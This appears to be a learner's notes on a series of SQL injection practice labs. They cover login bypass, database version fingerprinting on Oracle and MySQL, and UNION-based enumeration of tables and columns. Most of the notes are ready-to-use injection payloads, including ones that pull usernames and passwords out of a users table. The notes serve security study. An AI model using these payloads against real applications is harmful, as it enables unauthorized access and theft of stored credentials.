Resources:
- See SQL injection cheat sheet file.

## Lab 1: WHERE clause
1. Use **Burp Proxy** to see `GET` request when web page loads in the langing page
2. Send `GET` request to **Burp Repeater**
3. Update `URL` to exploit:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
4. Inject `' OR 1=1--` in `URL`: `GET /filter?category=Clothing%2c+shoes+and+accessories'+OR+1=1--`

Sucess!

## Lab 2: SQL injection vulnerability allowing login bypass

### Goal
Login as `administrator`
### SQL Attack
In order to inject `'--` to `username` parameter. Intercept and modify `csrf=qMlesLmPKt4BqoYVnLtS2vKbAr9JCprH&username=administrator'--&password=123`


## Lab 3: SQL injection attack, querying the Database type and version on Oracle

Add in `URL`:
```SQL
'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

## Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft
Add in `URL`:
```SQL
'+UNION+SELECT+@@version,+NULL#
```

## Lab 5: listing the Database contents on non-Oracle DB
Use `UNION` attack to retrieve data from other tables.
### Steps:
1. `'+UNION+SELECT+'abc','def'--` to see if `abc`, `def` are part of the returned data.
2. Use `information_schema.tables` to list tables names `'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--`
3. List **columns** from **taget table** using: `'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--`
4. Use `'+UNION+SELECT+username_abcdef,+password_abcdef+FROM+users_abcdef--`

## Lab 5: listing the Database contents on Oracle DB
Same steps as above but use `dual` and `all_tables` instead
1. `'+UNION+SELECT+'abc','def'+FROM+dual--`
2. `'+UNION+SELECT+table_name,NULL+FROM+all_tables--`

## Lab 6: UNION attack, determining the number of columns returned by the query
Add as many `NULL`s as possible to determine the number of columns on the other side of the query.
- `'+UNION+SELECT+NULL--`
- `'+UNION+SELECT+NULL,NULL--`
- ... and so on

## Lab 7: UNION attack, finding a column containing text
In order to find a column containing text, try:
- `'+UNION+SELECT+'abcdef',NULL,NULL--`
- `'+UNION+SELECT+NULL,'abcdef',NULL--`
- `'+UNION+SELECT+NULL,NULL,'abcdef'--`

Until one is successful

## Lab 8: UNION attack, retrieveing data from other tables
Login as `administrator` user
1. `'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--`
2. `'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users'--`
3. `'+UNION+SELECT+password,username+FROM+users--`

## Lab 9: UNION attack, retrieving multiple values in a single column
When selecting more than two columns value. Concatenation is needed:
 - `'+UNION+SELECT+NULL,username||'~'||password+FROM+users--`
